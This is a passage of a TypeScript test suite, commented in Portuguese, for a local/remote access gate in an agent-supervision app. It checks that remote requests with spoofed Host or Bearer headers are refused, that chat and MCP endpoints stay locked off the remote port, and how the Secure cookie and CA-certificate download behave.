    expect(h.permissionCalls).toEqual(['local POST /api/permissions/p1/decision']);
    const health = JSON.parse((await request(h.localBase, '/api/health')).body);
    expect(health).toMatchObject({ remote: false, permissions: true, messages: true });
  });
});

/** Abre o stream (SSE) e espera o primeiro pedaço; devolve como fechar. */
function openStream(base: string, headers: Record<string, string>): Promise<{ status: number; close: () => void }> {
  return new Promise((ok, fail) => {
    const req = http.request(new URL('/api/stream', base), { headers }, (res) => {
      res.once('data', () => ok({ status: res.statusCode ?? 0, close: () => req.destroy() }));
      if (res.statusCode !== 200) ok({ status: res.statusCode ?? 0, close: () => req.destroy() });
    });
    req.on('error', fail);
    req.end();
  });
}

describe('quem pode responder (o hook só espera se houver página que responda)', () => {
  it('celular logado com permissions conta como página que responde', async () => {
    const h = await start(['permissions']);
    const cookie = await login(h.remoteBase);
    expect(h.hub.localSize).toBe(0);
    const s = await openStream(h.remoteBase, { Cookie: cookie });
    expect(s.status).toBe(200);
    expect(h.hub.localSize).toBe(1);
    s.close();
  });

  it('celular só-ver não conta, nem imitando o Host local', async () => {
    const h = await start([]);
    const cookie = await login(h.remoteBase);
    const s = await openStream(h.remoteBase, { Cookie: cookie, Host: 'localhost' });
    expect(s.status).toBe(200);
    expect(h.hub.localSize).toBe(0);
    s.close();
  });
});

describe('GET /api/access (o que a página pode fazer)', () => {
  it('chat com agentes: desligado no celular por padrão; só com "chat" liberado e login; o MCP nunca pela porta remota', async () => {
    const body = { provider: 'claude', folder: '/x' };
    const off = await start(['permissions', 'messages', 'terminal', 'spawn']);
    const c1 = await login(off.remoteBase);
    const denied = await request(off.remoteBase, '/api/chat/agents', { method: 'POST', body, headers: { Cookie: c1, Host: 'localhost' } });
    expect(denied.status).toBe(403);
    expect(JSON.parse(denied.body).error).toMatch(/HABBLAUD_REMOTE_ALLOW/);
    expect((await request(off.remoteBase, '/api/chat/options', { headers: { Cookie: c1 } })).status).toBe(403);
    expect(JSON.parse((await request(off.remoteBase, '/api/access', { headers: { Cookie: c1 } })).body).chat).toBe(false);

    const on = await start(['permissions', 'chat']);
    expect((await request(on.remoteBase, '/api/chat/options')).status).toBe(401);
    const c2 = await login(on.remoteBase);
    expect(JSON.parse((await request(on.remoteBase, '/api/access', { headers: { Cookie: c2 } })).body).chat).toBe(true);
    expect((await request(on.remoteBase, '/api/chat/options', { headers: { Cookie: c2 } })).status).toBe(200);
    // Chegou ao serviço (o falso recusa com 400), não à trava.
    expect((await request(on.remoteBase, '/api/chat/agents', { method: 'POST', body, headers: { Cookie: c2 } })).status).toBe(400);
    // O MCP do permission tool: nem logado, nem com chat liberado, nem com Bearer e Host imitando localhost.
    for (const headers of [{ Cookie: c2 }, { Cookie: c2, Host: 'localhost', Authorization: 'Bearer t' }] as Array<Record<string, string>>) {
      const mcp = await request(on.remoteBase, '/api/chat/mcp/a1', { method: 'POST', body: {}, headers });
      expect(mcp.status).toBe(403);
    }
    // Na porta local continua como antes: sem Bearer, 401.
    expect((await request(on.localBase, '/api/chat/mcp/a1', { method: 'POST', body: {} })).status).toBe(401);
  });

  it('porta remota: só o liberado; porta local: tudo pelo Host local; Host da rede na local: nada', async () => {
    const h = await start(['permissions']);
    const cookie = await login(h.remoteBase);
    expect(JSON.parse((await request(h.remoteBase, '/api/access', { headers: { Cookie: cookie, Host: 'localhost' } })).body)).toEqual({
      remote: true,
      local: false,
      permissions: true,
      messages: false,
      terminal: false,
      spawn: false,
      world: false,
      chat: false,
    });
    expect(JSON.parse((await request(h.localBase, '/api/access')).body)).toEqual({ remote: false, local: true, permissions: true, messages: true, terminal: false, spawn: true, world: true, chat: true });
    expect(JSON.parse((await request(h.localBase, '/api/access', { headers: { Host: '192.168.1.5:4747' } })).body)).toMatchObject({
      local: false,
      permissions: false,
      messages: false,
      spawn: false,
      world: false,
    });
    expect((await request(h.remoteBase, '/api/access')).status).toBe(401);
  });
});

describe('cookie Secure e download da CA', () => {
  it('com HTTPS o cookie leva Secure; /remote/ca.crt é público e só existe com a CA', async () => {
    const tmp = tempDir();
    const caFile = join(tmp.dir, 'ca.crt');
    const gate = createRemoteGate({ config: CFG, sessions: new RemoteSessions(SECRET, CFG), secure: true, caFile });
    const server = http.createServer((req, res) => {
      if (!gate(req, res, new URL(req.url ?? '/', 'http://x'))) {
        res.writeHead(204);
        res.end();
      }
    });
    await new Promise<void>((ok) => server.listen(0, '127.0.0.1', ok));
    closers.push(async () => {
      await new Promise<void>((ok) => server.close(() => ok()));
      tmp.cleanup();
    });
    const base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
    const r = await request(base, '/api/remote/login', { method: 'POST', body: CREDS });
    expect(r.headers['set-cookie']?.[0]).toMatch(/; Secure$/);
    expect((await request(base, '/remote/ca.crt')).status).toBe(404);
    expect((await request(base, '/login')).body).not.toContain('/remote/ca.crt');
    const { writeFileSync } = await import('node:fs');
    writeFileSync(caFile, '-----BEGIN CERTIFICATE-----\nabc\n-----END CERTIFICATE-----\n');
    const ca = await request(base, '/remote/ca.crt');
    expect(ca.status).toBe(200);
    expect(ca.headers['content-type']).toBe('application/x-x509-ca-cert');
    expect((await request(base, '/login')).body).toContain('/remote/ca.crt');
  });
});
